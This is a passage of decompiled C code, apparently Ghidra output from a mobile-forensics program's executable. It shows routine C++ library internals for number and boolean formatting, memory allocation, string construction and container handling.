  undefined8 uStack_20;
  undefined4 local_18;
  
  puVar1 = (undefined8 *)param_1[1];
  local_28 = *puVar1;
  uStack_20 = puVar1[1];
  local_18 = *(undefined4 *)(puVar1 + 2);
  FUN_14042d700(param_2,*(undefined8 **)*param_1,param_3,(int *)&local_28,
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041ea30 | MOBILeditForensic.exe.c:676874] */
longlong * FUN_14041ea30(longlong *param_1,longlong *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  undefined8 *puVar2;
  ulonglong uVar3;
  undefined1 *puVar4;
  size_t _Size;
  undefined1 *puVar5;
  ulonglong uVar6;
  ulonglong *_Src;
  undefined1 auStack_a8 [32];
  undefined1 local_88 [24];
  undefined1 local_70 [71];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStack_a8;
  puVar2 = (undefined8 *)*param_1;
  puVar4 = local_88;
  if ((longlong)param_3 < 0) {
    local_88[0] = 0x2d;
    puVar4 = local_88 + 1;
  }
  _Src = local_28;
  uVar6 = -param_3;
  if (-1 < (longlong)param_3) {
    uVar6 = param_3;
  }
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar3 = uVar6 / 10;
    *(char *)_Src = (char)uVar6 + (char)uVar3 * -10 + '0';
    uVar6 = uVar3;
  } while (uVar3 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)(local_70 + -(longlong)puVar4) < (longlong)_Size) {
    puVar4 = local_70;
    puVar5 = local_88;
  }
  else {
    memcpy(puVar4,_Src,_Size);
    puVar4 = puVar4 + _Size;
    puVar5 = local_88;
    if (local_88 == puVar4) goto LAB_14041eb51;
  }
  do {
    uVar1 = *puVar5;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    puVar5 = puVar5 + 1;
    *(undefined1 *)(puVar2[2] + puVar2[1]) = uVar1;
    puVar2[2] = puVar2[2] + 1;
  } while (puVar5 != puVar4);
LAB_14041eb51:
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041eb90 | MOBILeditForensic.exe.c:676936] */
longlong FUN_14041eb90(undefined8 param_1,longlong param_2)

{
  if (-1 < param_2) {
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Negative precision.");
}


/* [VA: 0x14041ebb0 | MOBILeditForensic.exe.c:676948] */
longlong FUN_14041ebb0(undefined8 param_1,longlong param_2)

{
  if (-1 < param_2) {
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Negative width.");
}


/* [VA: 0x14041ebd0 | MOBILeditForensic.exe.c:676960] */
longlong * FUN_14041ebd0(longlong *param_1,longlong *param_2,ulonglong param_3)

{
  undefined8 *puVar1;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  puVar1 = (undefined8 *)param_1[1];
  local_28 = *puVar1;
  uStack_20 = puVar1[1];
  local_18 = *(undefined4 *)(puVar1 + 2);
  FUN_14042dbc0(param_2,*(undefined8 **)*param_1,param_3,(int *)&local_28,
                ((undefined8 *)*param_1)[3]);
  return param_2;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x14041ec20 | MOBILeditForensic.exe.c:676981] */
longlong * FUN_14041ec20(longlong *param_1,longlong *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  undefined8 *puVar2;
  ulonglong uVar3;
  undefined1 *puVar4;
  size_t _Size;
  undefined1 *puVar5;
  ulonglong *_Src;
  undefined8 uStack_b0;
  undefined1 auStack_a8 [32];
  undefined1 local_88 [24];
  undefined1 local_70 [71];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStack_a8;
  puVar2 = (undefined8 *)*param_1;
  _Src = local_28;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar3 = param_3 / 10;
    *(char *)_Src = (char)param_3 + (char)uVar3 * -10 + '0';
    param_3 = uVar3;
  } while (uVar3 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)_Size < 0x19) {
    uStack_b0 = 0x14041ecbf;
    memcpy(local_88,_Src,_Size);
    puVar4 = local_88 + _Size;
    if (local_88 == puVar4) goto LAB_14041ed19;
  }
  else {
    puVar4 = local_70;
  }
  puVar5 = local_88;
  do {
    uVar1 = *puVar5;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      uStack_b0 = 0x14041ecf9;
      (**(code **)*puVar2)(puVar2);
    }
    puVar5 = puVar5 + 1;
    *(undefined1 *)(puVar2[2] + puVar2[1]) = uVar1;
    puVar2[2] = puVar2[2] + 1;
  } while (puVar5 != puVar4);
LAB_14041ed19:
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041ed70 | MOBILeditForensic.exe.c:677035] */
longlong * FUN_14041ed70(longlong *param_1,longlong *param_2,byte param_3)

{
  undefined8 *puVar1;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  puVar1 = (undefined8 *)param_1[1];
  local_28 = *puVar1;
  uStack_20 = puVar1[1];
  local_18 = *(undefined4 *)(puVar1 + 2);
  FUN_140424240(param_2,*(undefined8 **)*param_1,param_3,(int *)&local_28,
                ((undefined8 *)*param_1)[3]);
  return param_2;
}


/* [VA: 0x14041edc0 | MOBILeditForensic.exe.c:677054] */
longlong * FUN_14041edc0(longlong *param_1,longlong *param_2,char param_3)

{
  char cVar1;
  undefined8 *puVar2;
  char *pcVar3;
  
  puVar2 = (undefined8 *)*param_1;
  pcVar3 = "false";
  if (param_3 != '\0') {
    pcVar3 = "true";
  }
  if (*pcVar3 == '\0') {
    *param_2 = (longlong)puVar2;
    return param_2;
  }
  do {
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
    if ((ulonglong)puVar2[3] < puVar2[2] + 1) {
      (**(code **)*puVar2)(puVar2);
    }
    *(char *)(puVar2[1] + puVar2[2]) = cVar1;
    puVar2[2] = puVar2[2] + 1;
  } while (*pcVar3 != '\0');
  *param_2 = (longlong)puVar2;
  return param_2;
}


/* [VA: 0x14041ee70 | MOBILeditForensic.exe.c:677085] */
void FUN_14041ee70(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision is not an integer.");
}


/* [VA: 0x14041ee90 | MOBILeditForensic.exe.c:677094] */
void FUN_14041ee90(void)

{
                    // WARNING: Subroutine does not return
  FUN_14043e170("Width is not an integer.");
}


/* [VA: 0x14041eed0 | MOBILeditForensic.exe.c:677103] */
undefined4 FUN_14041eed0(undefined8 *param_1,undefined8 *param_2)

{
  ulonglong uVar1;
  ulonglong uVar2;
  int iVar3;
  undefined3 uVar4;
  ulonglong _Size;
  
  uVar1 = param_2[2];
  if (0xf < (ulonglong)param_2[3]) {
    param_2 = (undefined8 *)*param_2;
  }
  uVar2 = param_1[2];
  if (0xf < (ulonglong)param_1[3]) {
    param_1 = (undefined8 *)*param_1;
  }
  _Size = uVar2;
  if (uVar1 < uVar2) {
    _Size = uVar1;
  }
  iVar3 = memcmp(param_1,param_2,_Size);
  uVar4 = (undefined3)((uint)iVar3 >> 8);
  if (iVar3 == 0) {
    if (uVar1 <= uVar2) {
      if (uVar2 == uVar1) {
        return 0;
      }
      goto LAB_14041ef2c;
    }
  }
  else if (-1 < iVar3) {
LAB_14041ef2c:
    return CONCAT31(uVar4,1);
  }
  return CONCAT31(uVar4,0xff);
}


/* [VA: 0x14041efd0 | MOBILeditForensic.exe.c:677143] */
ulonglong FUN_14041efd0(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (*param_2 < 0x666666666666667) {
    sVar3 = *param_2 * 0x28;
    if (sVar3 == 0) {
      return 0;
    }
    if (sVar3 < 0x1000) {
      uVar2 = FUN_140e361a4(sVar3);
      return uVar2;
    }
    if (sVar3 < sVar3 + 0x27) {
      lVar1 = FUN_140e361a4(sVar3 + 0x27);
      if (lVar1 != 0) {
        uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
        *(longlong *)(uVar2 - 8) = lVar1;
        return uVar2;
      }
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x14041f050 | MOBILeditForensic.exe.c:677176] */
ulonglong FUN_14041f050(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (*param_2 < 0x555555555555556) {
    sVar3 = *param_2 * 0x30;
    if (sVar3 == 0) {
      return 0;
    }
    if (sVar3 < 0x1000) {
      uVar2 = FUN_140e361a4(sVar3);
      return uVar2;
    }
    if (sVar3 < sVar3 + 0x27) {
      lVar1 = FUN_140e361a4(sVar3 + 0x27);
      if (lVar1 != 0) {
        uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
        *(longlong *)(uVar2 - 8) = lVar1;
        return uVar2;
      }
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x14041f0d0 | MOBILeditForensic.exe.c:677209] */
ulonglong FUN_14041f0d0(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (*param_2 < 0x2aaaaaaaaaaaaab) {
    sVar3 = *param_2 * 0x60;
    if (sVar3 == 0) {
      return 0;
    }
    if (sVar3 < 0x1000) {
      uVar2 = FUN_140e361a4(sVar3);
      return uVar2;
    }
    if (sVar3 < sVar3 + 0x27) {
      lVar1 = FUN_140e361a4(sVar3 + 0x27);
      if (lVar1 != 0) {
        uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
        *(longlong *)(uVar2 - 8) = lVar1;
        return uVar2;
      }
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x14041f150 | MOBILeditForensic.exe.c:677242] */
ulonglong FUN_14041f150(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (*param_2 < 0x800000000000000) {
    sVar3 = *param_2 * 0x20;
    if (sVar3 == 0) {
      return 0;
    }
    if (sVar3 < 0x1000) {
      uVar2 = FUN_140e361a4(sVar3);
      return uVar2;
    }
    if (sVar3 < sVar3 + 0x27) {
      lVar1 = FUN_140e361a4(sVar3 + 0x27);
      if (lVar1 != 0) {
        uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
        *(longlong *)(uVar2 - 8) = lVar1;
        return uVar2;
      }
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x14041f1c0 | MOBILeditForensic.exe.c:677275] */
ulonglong FUN_14041f1c0(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  
  if (*param_2 < 0x2000000000000000) {
    uVar2 = *param_2 * 8;
    if (uVar2 == 0) {
      return 0;
    }
    if (uVar2 < 0x1000) {
      uVar2 = FUN_140e361a4(uVar2);
      return uVar2;
    }
    if (uVar2 < uVar2 + 0x27) {
      lVar1 = FUN_140e361a4(uVar2 + 0x27);
      if (lVar1 != 0) {
        uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
        *(longlong *)(uVar2 - 8) = lVar1;
        return uVar2;
      }
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x14041f240 | MOBILeditForensic.exe.c:677307] */
ulonglong FUN_14041f240(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  size_t sVar3;
  
  if (*param_2 < 0x1000000000000000) {
    sVar3 = *param_2 * 0x10;
    if (sVar3 == 0) {
      return 0;
    }
    if (sVar3 < 0x1000) {
      uVar2 = FUN_140e361a4(sVar3);
      return uVar2;
    }
    if (sVar3 < sVar3 + 0x27) {
      lVar1 = FUN_140e361a4(sVar3 + 0x27);
      if (lVar1 != 0) {
        uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
        *(longlong *)(uVar2 - 8) = lVar1;
        return uVar2;
      }
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
  }
                    // WARNING: Subroutine does not return
  FUN_1400eab20();
}


/* [VA: 0x14041f2b0 | MOBILeditForensic.exe.c:677340] */
ulonglong FUN_14041f2b0(undefined8 param_1,ulonglong *param_2)

{
  longlong lVar1;
  ulonglong uVar2;
  
  *param_2 = *param_2 + 1;
  uVar2 = *param_2;
  if (*param_2 == 0) {
    *param_2 = *param_2 - 1;
    return 0;
  }
  if (uVar2 < 0x1000) {
    uVar2 = FUN_140e361a4(uVar2);
    *param_2 = *param_2 - 1;
    return uVar2;
  }
  if (uVar2 + 0x27 <= uVar2) {
                    // WARNING: Subroutine does not return
    FUN_1400eab20();
  }
  lVar1 = FUN_140e361a4(uVar2 + 0x27);
  if (lVar1 != 0) {
    uVar2 = lVar1 + 0x27U & 0xffffffffffffffe0;
    *(longlong *)(uVar2 - 8) = lVar1;
    *param_2 = *param_2 - 1;
    return uVar2;
  }
                    // WARNING: Subroutine does not return
  _invalid_parameter_noinfo_noreturn();
}


/* [VA: 0x14041f320 | MOBILeditForensic.exe.c:677374] */
void FUN_14041f320(ulonglong *param_1,undefined4 *param_2,ulonglong param_3,undefined8 param_4)

{
  void *pvVar1;
  undefined4 *puVar2;
  longlong lVar3;
  ulonglong *puVar4;
  undefined4 *puVar5;
  ulonglong *puVar6;
  ulonglong uVar7;
  void *pvVar8;
  undefined4 *puVar9;
  longlong *plVar10;
  ulonglong uVar11;
  ulonglong *puVar12;
  
  puVar2 = (undefined4 *)*param_1;
  uVar7 = (longlong)(param_1[2] - (longlong)puVar2) / 0x60;
  if (uVar7 < param_3) {
    if (0x2aaaaaaaaaaaaaa < param_3) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    uVar11 = 0x2aaaaaaaaaaaaaa;
    if ((uVar7 <= 0x2aaaaaaaaaaaaaa - (uVar7 >> 1)) &&
       (uVar11 = (uVar7 >> 1) + uVar7, uVar11 < param_3)) {
      uVar11 = param_3;
    }
    if (puVar2 != (undefined4 *)0x0) {
      puVar9 = (undefined4 *)param_1[1];
      for (; puVar2 != puVar9; puVar2 = puVar2 + 0x18) {
        FUN_1404370d0((longlong)puVar2);
      }
      pvVar1 = (void *)*param_1;
      pvVar8 = pvVar1;
      if ((0xfff < (ulonglong)(((longlong)(param_1[2] - (longlong)pvVar1) / 0x60) * 0x60)) &&
         (pvVar8 = *(void **)((longlong)pvVar1 - 8),
         0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar8)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pvVar8);
      *param_1 = 0;
      param_1[1] = 0;
      param_1[2] = 0;
    }
    FUN_14043aa20(param_1,uVar11);
    puVar2 = FUN_14042a440((longlong)param_2,param_3,(undefined4 *)*param_1,param_1);
    param_1[1] = (ulonglong)puVar2;
  }
  else {
    puVar9 = (undefined4 *)param_1[1];
    lVar3 = ((longlong)puVar9 - (longlong)puVar2) / 6 +
            ((longlong)puVar9 - (longlong)puVar2 >> 0x3f);
    uVar7 = (lVar3 >> 4) - (lVar3 >> 0x3f);
    if (uVar7 < param_3) {
      if (puVar2 != puVar9) {
        do {
          FUN_140437650(puVar2,param_2,puVar9,param_4);
          puVar9 = (undefined4 *)param_1[1];
          puVar2 = puVar2 + 0x18;
          param_2 = param_2 + 0x18;
        } while (puVar2 != puVar9);
      }
      puVar2 = FUN_14042a440((longlong)param_2,param_3 - uVar7,puVar9,param_1);
      param_1[1] = (ulonglong)puVar2;
    }
    else {
      puVar9 = puVar2 + param_3 * 0x18;
      if (param_3 != 0) {
        puVar12 = (ulonglong *)(puVar2 + 0xc);
        puVar6 = (ulonglong *)(param_2 + 8);
        do {
          puVar4 = puVar6 + -3;
          *puVar2 = (int)puVar6[-4];
          if (puVar12 + -5 != puVar4) {
            if (0xf < *puVar6) {
              puVar4 = (ulonglong *)*puVar4;
            }
            FUN_140295800((longlong *)(puVar12 + -5),puVar4,puVar6[-1]);
          }
          *(char *)(puVar12 + -1) = (char)puVar6[1];
          if (puVar12 != puVar6 + 2) {
            uVar7 = *puVar12;
            plVar10 = *(longlong **)(uVar7 + 8);
            FUN_1403e9060(puVar12,puVar12,plVar10);
            *(ulonglong *)(uVar7 + 8) = uVar7;
            *(ulonglong *)uVar7 = uVar7;
            *(ulonglong *)(uVar7 + 0x10) = uVar7;
            puVar12[1] = 0;
            FUN_140420320((longlong *)puVar12,(longlong *)(puVar6 + 2),plVar10,param_4);
          }
          puVar4 = puVar6 + 4;
          if (puVar12 + 2 != puVar4) {
            if (0xf < puVar6[7]) {
              puVar4 = (ulonglong *)*puVar4;
            }
            FUN_140295800((longlong *)(puVar12 + 2),puVar4,puVar6[6]);
          }
          puVar2 = puVar2 + 0x18;
          puVar12 = puVar12 + 0xc;
          puVar6 = puVar6 + 0xc;
          param_3 = param_3 - 1;
        } while (param_3 != 0);
      }
      puVar2 = (undefined4 *)param_1[1];
      for (puVar5 = puVar9; puVar5 != puVar2; puVar5 = puVar5 + 0x18) {
        FUN_1404370d0((longlong)puVar5);
      }
      param_1[1] = (ulonglong)puVar9;
    }
  }
  return;
}


/* [VA: 0x14041f600 | MOBILeditForensic.exe.c:677491] */
void FUN_14041f600(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140e361a4(0x68);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  return;
}


/* [VA: 0x14041f630 | MOBILeditForensic.exe.c:677506] */
void FUN_14041f630(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140e361a4(0x68);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  return;
}


/* [VA: 0x14041f660 | MOBILeditForensic.exe.c:677521] */
void FUN_14041f660(void)

{
  longlong lVar1;
  
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  return;
}


/* [VA: 0x14041f690 | MOBILeditForensic.exe.c:677536] */
undefined8 * FUN_14041f690(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  longlong *plVar4;
  
  uVar2 = *param_1;
  puVar3 = (undefined8 *)FUN_140e361a4(0x68);
  FUN_140293c50(puVar3 + 4,param_2);
  plVar4 = puVar3 + 8;
  plVar1 = param_2 + 4;
  *(undefined1 *)(puVar3 + 0xc) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined1 *)(param_2 + 8)) {
  case 0:
    *plVar4 = *plVar1;
    *(undefined1 *)(puVar3 + 0xc) = 0;
    break;
  case 1:
    *plVar4 = *plVar1;
    *(undefined1 *)(puVar3 + 0xc) = 1;
    break;
  case 2:
    FUN_140293c50(plVar4,plVar1);
    *(undefined1 *)(puVar3 + 0xc) = 2;
    break;
  case 3:
    FUN_14041bf80(plVar4,0,plVar1);
    *(undefined1 *)(puVar3 + 0xc) = 3;
    break;
  case 4:
    *(undefined1 *)(puVar3 + 0xc) = 4;
  }
  *puVar3 = uVar2;
  puVar3[1] = uVar2;
  puVar3[2] = uVar2;
  *(undefined2 *)(puVar3 + 3) = 0;
  return puVar3;
}


/* [VA: 0x14041f780 | MOBILeditForensic.exe.c:677581] */
undefined8 * FUN_14041f780(undefined8 *param_1,undefined4 *param_2)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  
  uVar1 = *param_1;
  puVar2 = (undefined8 *)FUN_140e361a4(0x58);
  *(undefined4 *)(puVar2 + 4) = *param_2;
  *(undefined4 *)(puVar2 + 5) = param_2[2];
  puVar2[6] = *(undefined8 *)(param_2 + 4);
  FUN_140293c50(puVar2 + 7,(undefined8 *)(param_2 + 6));
  *puVar2 = uVar1;
  puVar2[1] = uVar1;
  puVar2[2] = uVar1;
  *(undefined2 *)(puVar2 + 3) = 0;
  return puVar2;
}


/* [VA: 0x14041f800 | MOBILeditForensic.exe.c:677602] */
undefined8 * FUN_14041f800(undefined8 param_1,undefined8 param_2,undefined8 *param_3)

{
  longlong *plVar1;
  undefined8 *puVar2;
  longlong *plVar3;
  
  puVar2 = (undefined8 *)FUN_140e361a4(0x68);
  FUN_140293c50(puVar2 + 4,param_3);
  plVar3 = puVar2 + 8;
  plVar1 = param_3 + 4;
  *(undefined1 *)(puVar2 + 0xc) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined1 *)(param_3 + 8)) {
  case 0:
    *plVar3 = *plVar1;
    *(undefined1 *)(puVar2 + 0xc) = 0;
    break;
  case 1:
    *plVar3 = *plVar1;
    *(undefined1 *)(puVar2 + 0xc) = 1;
    break;
  case 2:
    FUN_140293c50(plVar3,plVar1);
    *(undefined1 *)(puVar2 + 0xc) = 2;
    break;
  case 3:
    FUN_14041bf80(plVar3,0,plVar1);
    *(undefined1 *)(puVar2 + 0xc) = 3;
    break;
  case 4:
    *(undefined1 *)(puVar2 + 0xc) = 4;
  }
  *puVar2 = param_2;
  puVar2[1] = param_2;
  puVar2[2] = param_2;
  *(undefined2 *)(puVar2 + 3) = 0;
  return puVar2;
}


/* [VA: 0x14041f8f0 | MOBILeditForensic.exe.c:677645] */
undefined8 * FUN_14041f8f0(undefined8 param_1,undefined8 param_2,undefined4 *param_3)

{
  undefined8 *puVar1;
  
  puVar1 = (undefined8 *)FUN_140e361a4(0x58);
  *(undefined4 *)(puVar1 + 4) = *param_3;
  *(undefined4 *)(puVar1 + 5) = param_3[2];
  puVar1[6] = *(undefined8 *)(param_3 + 4);
  FUN_140293c50(puVar1 + 7,(undefined8 *)(param_3 + 6));
  *puVar1 = param_2;
  puVar1[1] = param_2;
  puVar1[2] = param_2;
  *(undefined2 *)(puVar1 + 3) = 0;
  return puVar1;
}


/* [VA: 0x14041f990 | MOBILeditForensic.exe.c:677664] */
void FUN_14041f990(undefined8 *param_1,void *param_2,size_t param_3)

{
  undefined1 *puVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  longlong lVar4;
  void *_Dst;
  
  if (0x7fffffffffffffff < param_3) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  if (param_3 < 0x10) {
    param_1[2] = param_3;
    param_1[3] = 0xf;
    memcpy(param_1,param_2,param_3);
    *(undefined1 *)(param_3 + (longlong)param_1) = 0;
    return;
  }
  uVar2 = param_3 | 0xf;
  if (uVar2 < 0x8000000000000000) {
    if (uVar2 < 0x16) {
      uVar2 = 0x16;
    }
    puVar1 = (undefined1 *)(uVar2 + 1);
    if (puVar1 == (undefined1 *)0x0) {
      _Dst = (void *)0x0;
      goto LAB_14041fa5b;
    }
    if (puVar1 < (undefined1 *)0x1000) {
      _Dst = (void *)FUN_140e361a4((size_t)puVar1);
      goto LAB_14041fa5b;
    }
    puVar3 = (undefined1 *)(uVar2 + 0x28);
    if (puVar3 <= puVar1) {
                    // WARNING: Subroutine does not return
      FUN_1400eab20();
    }
  }
  else {
    puVar3 = &DAT_8000000000000027;
    uVar2 = 0x7fffffffffffffff;
  }
  lVar4 = FUN_140e361a4((size_t)puVar3);
  if (lVar4 == 0) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  _Dst = (void *)(lVar4 + 0x27U & 0xffffffffffffffe0);
  *(longlong *)((longlong)_Dst - 8) = lVar4;
LAB_14041fa5b:
  *param_1 = _Dst;
  param_1[2] = param_3;
  param_1[3] = uVar2;
  memcpy(_Dst,param_2,param_3);
  *(undefined1 *)((longlong)_Dst + param_3) = 0;
  return;
}


/* [VA: 0x14041faa0 | MOBILeditForensic.exe.c:677726] */
void FUN_14041faa0(undefined8 *param_1,undefined8 *param_2,ulonglong param_3)

{
  undefined1 *puVar1;
  undefined8 uVar2;
  ulonglong uVar3;
  undefined1 *puVar4;
  longlong lVar5;
  void *_Dst;
  
  if (0x7fffffffffffffff < param_3) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  if (param_3 < 0x10) {
    param_1[2] = param_3;
    param_1[3] = 0xf;
    uVar2 = param_2[1];
    *param_1 = *param_2;
    param_1[1] = uVar2;
    return;
  }
  uVar3 = param_3 | 0xf;
  if (uVar3 < 0x8000000000000000) {
    if (uVar3 < 0x16) {
      uVar3 = 0x16;
    }
    puVar1 = (undefined1 *)(uVar3 + 1);
    if (puVar1 == (undefined1 *)0x0) {
      _Dst = (void *)0x0;
      goto LAB_14041fb61;
    }
    if (puVar1 < (undefined1 *)0x1000) {
      _Dst = (void *)FUN_140e361a4((size_t)puVar1);
      goto LAB_14041fb61;
    }
    puVar4 = (undefined1 *)(uVar3 + 0x28);
    if (puVar4 <= puVar1) {
                    // WARNING: Subroutine does not return
      FUN_1400eab20();
    }
  }
  else {
    puVar4 = &DAT_8000000000000027;
    uVar3 = 0x7fffffffffffffff;
  }
  lVar5 = FUN_140e361a4((size_t)puVar4);
  if (lVar5 == 0) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  _Dst = (void *)(lVar5 + 0x27U & 0xffffffffffffffe0);
  *(longlong *)((longlong)_Dst - 8) = lVar5;
LAB_14041fb61:
  *param_1 = _Dst;
  param_1[2] = param_3;
  param_1[3] = uVar3;
  memcpy(_Dst,param_2,param_3 + 1);
  return;
}


/* [VA: 0x14041fba0 | MOBILeditForensic.exe.c:677789] */
void FUN_14041fba0(ulonglong *param_1,void *param_2,undefined8 param_3,ulonglong param_4)

{
  undefined1 *puVar1;
  undefined1 *puVar2;
  ulonglong uVar3;
  ulonglong *puVar4;
  ulonglong uVar5;
  ulonglong *_Dst;
  
  puVar4 = (ulonglong *)0x0;
  param_1[3] = 0xf;
  param_1[2] = 0;
  if (0x7fffffffffffffff < param_4) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  _Dst = param_1;
  if (param_4 < 0x10) goto LAB_14041fc76;
  uVar5 = param_4 | 0xf;
  if (uVar5 < 0x8000000000000000) {
    if (uVar5 < 0x16) {
      uVar5 = 0x16;
    }
    puVar1 = (undefined1 *)(uVar5 + 1);
    if (puVar1 != (undefined1 *)0x0) {
      if ((undefined1 *)0xfff < puVar1) {
        puVar2 = (undefined1 *)(uVar5 + 0x28);
        if (puVar2 <= puVar1) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        goto LAB_14041fc0c;
      }
      puVar4 = (ulonglong *)FUN_140e361a4((size_t)puVar1);
    }
  }
  else {
    puVar2 = &DAT_8000000000000027;
    uVar5 = 0x7fffffffffffffff;
LAB_14041fc0c:
    uVar3 = FUN_140e361a4((size_t)puVar2);
    if (uVar3 == 0) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    puVar4 = (ulonglong *)(uVar3 + 0x27 & 0xffffffffffffffe0);
    puVar4[-1] = uVar3;
  }
  *param_1 = (ulonglong)puVar4;
  param_1[3] = uVar5;
  if (0xf < uVar5) {
    _Dst = puVar4;
  }
LAB_14041fc76:
  memmove(_Dst,param_2,param_4);
  param_1[2] = param_4;
  *(undefined1 *)((longlong)_Dst + param_4) = 0;
  return;
}


/* [VA: 0x14041fd90 | MOBILeditForensic.exe.c:677852] */
void FUN_14041fd90(undefined8 *param_1,undefined8 *param_2)

{
  int *piVar1;
  undefined8 local_18;
  undefined8 uStack_10;
  
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_18 = *param_2;
  uStack_10 = param_2[1];
  FUN_140435b60(param_1,&local_18);
  return;
}


/* [VA: 0x14041fdd0 | MOBILeditForensic.exe.c:677873] */
void FUN_14041fdd0(undefined8 *param_1,ulonglong param_2,undefined8 *param_3,longlong *param_4)

{
  longlong lVar1;
  size_t _Size;
  void *_Dst;
  
  if (param_2 != 0) {
    if (0x7fffffffffffffff < param_2) {
                    // WARNING: Subroutine does not return
      FUN_1400e35b0();
    }
    if (param_2 < 0x1000) {
      _Dst = (void *)FUN_140e361a4(param_2);
    }
    else {
      if (param_2 + 0x27 <= param_2) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar1 = FUN_140e361a4(param_2 + 0x27);
      if (lVar1 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      _Dst = (void *)(lVar1 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)((longlong)_Dst - 8) = lVar1;
    }
    *param_1 = _Dst;
    param_1[1] = _Dst;
    param_1[2] = (longlong)_Dst + param_2;
    _Size = *param_4 - (longlong)*param_3;
    memmove(_Dst,(void *)*param_3,_Size);
    param_1[1] = _Size + (longlong)_Dst;
  }
  return;
}
